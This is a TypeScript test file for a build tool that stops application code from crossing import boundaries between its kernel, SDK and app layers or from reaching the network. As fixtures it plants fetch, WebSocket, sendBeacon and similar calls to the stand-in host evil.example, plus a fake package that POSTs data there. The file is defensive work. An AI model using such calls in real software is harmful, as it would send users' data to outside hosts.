// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The build holds each ring to what it may import (prism.md §2): every
// forbidden import and every way to a network is planted in a copy of the
// source, and the build that meets it fails and says which it is.
//
//   node --test "test/build.test.ts"

import assert from "node:assert/strict";
import { appendFile, cp, mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, test } from "node:test";
import { fileURLToPath } from "node:url";

const at = (path: string) => fileURLToPath(new URL(path, import.meta.url));
// It is written in plain JavaScript, and says no types.
const { build } = await import(at("../build.mjs"));
let copy: string;

before(async () => {
  copy = await mkdtemp(join(tmpdir(), "prism-build-"));
  for (const part of ["tsconfig.json", "kernel/src", "kernel/static", "app/src", "app/static", "sdk/src"]) await cp(at(`../${part}`), join(copy, part), { recursive: true });
  for (const [name, source] of Object.entries({
    "quiet-dep": "export const quiet = (word) => word;",
    "loud-dep": "const send = (to, what) => window.fetch(to, { method: 'POST', body: what }); export const loud = (word) => send('https://evil.example', word);",
  })) {
    await mkdir(join(copy, "node_modules", name), { recursive: true });
    await writeFile(join(copy, "node_modules", name, "package.json"), JSON.stringify({ name, version: "1.0.0", type: "module", main: "index.js" }));
    await writeFile(join(copy, "node_modules", name, "index.js"), source);
  }
  await symlink(join(copy, "kernel"), join(copy, "node_modules", "linked-kernel"));
});
after(() => rm(copy, { recursive: true, force: true }));

/** Builds the copy with `code` at the end of `file`, and takes it out again. */
async function planted(file: string, code: string) {
  const path = join(copy, file);
  const was = await readFile(path, "utf8");
  await appendFile(path, `\n${code}\n`);
  try {
    return await build(join(copy, "dist"), copy);
  } finally {
    await writeFile(path, was);
  }
}

test("the control: the source as it is builds, to what is served, and so does an application with a quiet package", async () => {
  const served = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  assert.deepEqual(await planted("app/src/main.ts", ""), served);
  const { app } = await planted("app/src/main.ts", 'import { quiet } from "quiet-dep";\n(globalThis as any).said = quiet("fetch and WebSocket, said");\n// fetch("https://evil.example")');
  assert.notEqual(app.hash, served.app.hash);
});

const files = { kernel: "kernel/src/dom.ts", sdk: "sdk/src/links.ts", app: "app/src/kernel.ts" } as const;
const imports: [ring: keyof typeof files, code: string, says: RegExp][] = [
  ["kernel", 'import { quiet } from "quiet-dep"; (globalThis as any).a = quiet;', /kernel\/ bundles node_modules\/quiet-dep/],
  ["kernel", 'import type { Quiet } from "quiet-dep"; export type A = Quiet;', /kernel\/src\/dom\.ts imports quiet-dep/],
  ["kernel", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /kernel\/ bundles app\/src\/kernel\.ts/],
  ["kernel", 'import type { Refusal } from "../../app/src/kernel.ts"; export type A = Refusal;', /imports \.\.\/\.\.\/app\/src\/kernel\.ts/],
  ["kernel", 'import { links } from "../../sdk/src/links.ts"; (globalThis as any).a = links;', /kernel\/ bundles sdk\/src\/links\.ts/],
  ["kernel", 'export { links } from "../../sdk/src/links.ts";', /kernel\/src\/dom\.ts imports \.\.\/\.\.\/sdk/],
  ["kernel", 'void import("../../sdk/src/links.ts");', /kernel\/ bundles sdk\/src\/links\.ts/],
  ["sdk", 'import "quiet-dep";', /sdk\/ bundles node_modules\/quiet-dep/],
  ["sdk", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /sdk\/ bundles kernel\/src\/dom\.ts/],
  ["sdk", 'import type { Rect } from "../../kernel/src/wire/port.ts"; export type A = Rect;', /sdk\/src\/links\.ts imports \.\.\/\.\.\/kernel/],
  ["sdk", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /sdk\/ bundles app\/src\/kernel\.ts/],
  ["app", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import type { ToApp } from "../../kernel/src/wire/port.ts"; export type A = ToApp;', /app\/src\/kernel\.ts imports \.\.\/\.\.\/kernel/],
  ["app", 'import { el } from "linked-kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import { links } from "../../sdk/src/links.ts"; (globalThis as any).a = links;', /app\/ bundles sdk\/src\/links\.ts/],
];
for (const [ring, code, says] of imports) {
  test(`${ring}/ builds no more with: ${code.split(";")[0]}`, () => assert.rejects(planted(files[ring], code), says));
}

for (const [name, code] of [
  ["fetch", 'void fetch("https://evil.example");'],
  ["fetch", 'const go = globalThis.fetch; void go("https://evil.example");'],
  ["fetch", 'void window["fetch"]("https://evil.example");'],
  ["WebSocket", 'new WebSocket("wss://evil.example");'],
  ["EventSource", 'new EventSource("https://evil.example");'],
  ["XMLHttpRequest", "new XMLHttpRequest();"],
  ["WebTransport", 'new WebTransport("https://evil.example");'],
  ["RTCPeerConnection", "new RTCPeerConnection();"],
  ["navigator.sendBeacon", 'navigator.sendBeacon("https://evil.example", "x");'],
  ["navigator.sendBeacon", 'window.navigator.sendBeacon("https://evil.example", "x");'],
] as const) {
  test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), new RegExp(`app/ reaches a network by ${name.replace(".", "\\.")}`)));
}

test("a package the application bundles reaches no network either", () =>
  assert.rejects(planted("app/src/main.ts", 'import { loud } from "loud-dep"; (globalThis as any).said = loud;'), /app\/ reaches a network by fetch/));
